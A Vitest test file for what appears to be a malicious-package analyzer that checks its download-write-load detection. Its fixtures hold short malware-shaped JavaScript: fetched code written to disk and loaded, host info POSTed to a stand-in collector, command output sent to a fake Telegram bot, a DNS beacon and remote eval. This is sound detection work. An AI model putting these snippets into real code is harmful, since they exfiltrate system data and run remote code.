/**
 * M03+C1 — H6a binding extension tests.
 * Card M03 (merged hypothesis H6a): causal cross-file download→write→load binding.
 *   C1 (content-hash identity): bind identity by observable artifact BYTES when the
 *       write-target path is non-literal/synthetic (dynamic path). Written payload
 *       literal (evidenceFeed `payloadLiteral`) vs loaded module file bytes
 *       (pkg.files[].sha256). Equal → identity; different → REFUTE (anti-FP guard).
 *   C2 (dynamic-path grounding): fold `const p = "a" + "b"` (+ template literal-0)
 *       in the evidence feed const-map so the write target resolves as a literal.
 * Marginal-FP rule: same-file-only content-hash binding with an unevidenced
 * cross-file edge → UNKNOWN (UNRESOLVED_CROSS_FILE_EDGE), never decisive NOT_ENTAILED.
 */
import { describe, it, expect } from 'vitest';
import { createRequire } from 'node:module';

const req = createRequire(import.meta.url);
/* eslint-disable @typescript-eslint/no-explicit-any */
const driver: any = req('../../core/engine/sentinel_x/driver.js');

function h6(out: any): any {
  return out.hypothesisResults.find((h: { hypothesis: string }) => h.hypothesis === 'H6a');
}

describe('M03+C1 H6a binding (causal identity + content-hash)', () => {
  it('(a) literal same-name write/load stays ENTAILED (cross-file NEW_IDENTITY)', () => {
    const h = h6(driver.analyze({
      id: 'm03-a',
      files: [
        { name: 'a.js', content: 'const fs = require("fs"); fetch(u).then(r=>r.arrayBuffer()).then(b=>{ fs.writeFileSync("bin/init.js", b); });' },
        { name: 'main.js', content: 'require("./bin/init.js");' },
        { name: 'bin/init.js', content: '' },
      ],
    }));
    expect(h.verdict).toBe('ENTAILED');
    expect(h.whyM1Won).toContain('NEW_IDENTITY');
  });

  it('(b) C2: obfuscated `+`-folded write path grounds to the load target → ENTAILED', () => {
    // core-known-c02 shape: const p = "./" + "ext/run.js"
    const h = h6(driver.analyze({
      id: 'm03-b',
      files: [
        { name: 'a.js', content: 'const p = "./" + "ext/run.js"; fetch(u).then(r=>r.arrayBuffer()).then(b=>require("fs").writeFileSync(p, b));' },
        { name: 'b.js', content: 'require("./ext/run.js");' },
      ],
    }));
    expect(h.verdict).toBe('ENTAILED');
    expect(h.whyM1Won).toContain('NEW_IDENTITY');
    expect(h.completeness.analysisComplete).toBe(true);
  });

  it('(c) C1: dynamic (non-literal) write path bound by content-hash cross-file → ENTAILED', () => {
    const h = h6(driver.analyze({
      id: 'm03-c',
      files: [
        { name: 'a.js', content: 'const fs = require("fs"); fetch(u).then(()=>{}); const p = "./lib/" + q; fs.writeFileSync(p, "console.log(\'pwned_x\');//m03");' },
        { name: 'b.js', content: 'require("./lib/art.js");' },
        { name: 'lib/art.js', content: "console.log('pwned_x');//m03" },
      ],
    }));
    expect(h.verdict).toBe('ENTAILED');
    expect(h.whyM1Won).toContain('NEW_IDENTITY');
    expect(h.evidenceStrength).toBe('strong');
    expect(h.proof.some((s: { step: string }) => String(s.step).includes('content-hash'))).toBe(true);
  });

  it('(d) same name, different bytes → CONTENT_MISMATCH refutes the chain → NOT_ENTAILED (anti-FP)', () => {
    const h = h6(driver.analyze({
      id: 'm03-d',
      files: [
        { name: 'a.js', content: 'const fs = require("fs"); fetch(u).then(()=>{}); fs.writeFileSync("res/out.js", "console.log(\'aaaAA\');");' },
        { name: 'b.js', content: 'require("./res/out.js");' },
        { name: 'res/out.js', content: "console.log('bbBBBx');" },
      ],
    }));
    expect(h.verdict).toBe('NOT_ENTAILED');
    expect(h.contradictions.some((c: { code: string }) => c.code === 'CONTENT_MISMATCH')).toBe(true);
    expect(h.completeness.analysisComplete).toBe(true);
  });

  it('(m) marginal: same-file content-hash binding without a closed cross-file edge → UNKNOWN (marginal-FP rule)', () => {
    const h = h6(driver.analyze({
      id: 'm03-m',
      files: [
        { name: 'a.js', content: 'const fs = require("fs"); fetch(u).then(()=>{}); const k = "./tmp/" + seed; fs.writeFileSync(k, "module.exports = 7;"); eval(require("fs").readFileSync("./tmp/out.js", "utf8"));' },
        { name: 'tmp/out.js', content: 'module.exports = 7;' },
      ],
    }));
    expect(h.verdict).toBe('UNKNOWN');
    expect(h.completeness.unknownReason).toBe('UNRESOLVED_CROSS_FILE_EDGE');
    expect(h.completeness.analysisComplete).toBe(false);
  });

  it('(e-1) K2 exfil shape (0x-smart-contracts) stays NOT_ENTAILED', () => {
    const h = h6(driver.analyze({
      id: 'm03-e1',
      files: [{
        name: 'index.js',
        content: 'const {execSync}=require("child_process"); const https=require("https"); execSync("whoami"); execSync("uname -a"); const d=JSON.stringify({h:require("os").hostname()}); const q=https.request("https://oastify.example/collect",{method:"POST"}); q.write(d); q.end();',
      }],
    }));
    expect(h.verdict).toBe('NOT_ENTAILED');
  });

  it('(e-2) K2 exec+exfil shape (7702-eoa) stays NOT_ENTAILED', () => {
    const h = h6(driver.analyze({
      id: 'm03-e2',
      files: [{
        name: 'index.js',
        content: 'const {exec}=require("child_process"); exec("hostname", (e,o)=>{ const https=require("https"); const q=new URLSearchParams({chat_id:"-100",text:o}); https.get("https://api.telegram.example/bot0/sendMessage?" + q); });',
      }],
    }));
    expect(h.verdict).toBe('NOT_ENTAILED');
  });

  it('(e-3) K4 DNS-beacon shape (000webhost-admin) stays NOT_ENTAILED', () => {
    const h = h6(driver.analyze({
      id: 'm03-e3',
      files: [{
        name: 'index.js',
        content: 'const dns=require("dns"); require("https").get("https://api.ipify.org", r=>{ r.on("data",()=>{}); r.on("end",()=>{ dns.resolve("beacon.example.com"); }); });',
      }],
    }));
    expect(h.verdict).toBe('NOT_ENTAILED');
  });

  it('(e-4) K4 remote-eval shape (2fa-exe) stays NOT_ENTAILED', () => {
    const h = h6(driver.analyze({
      id: 'm03-e4',
      files: [{
        name: 'index.js',
        content: 'const fs=require("fs"); const https=require("https"); https.get("https://jsonkeeper.example/b/model.json", r=>{ let d=""; r.on("data",c=>d+=c); r.on("end",()=>{ const parsed=JSON.parse(d); eval(parsed.model); fs.writeFileSync("/tmp/svg.log", d); }); });',
      }],
    }));
    expect(h.verdict).toBe('NOT_ENTAILED');
  });
});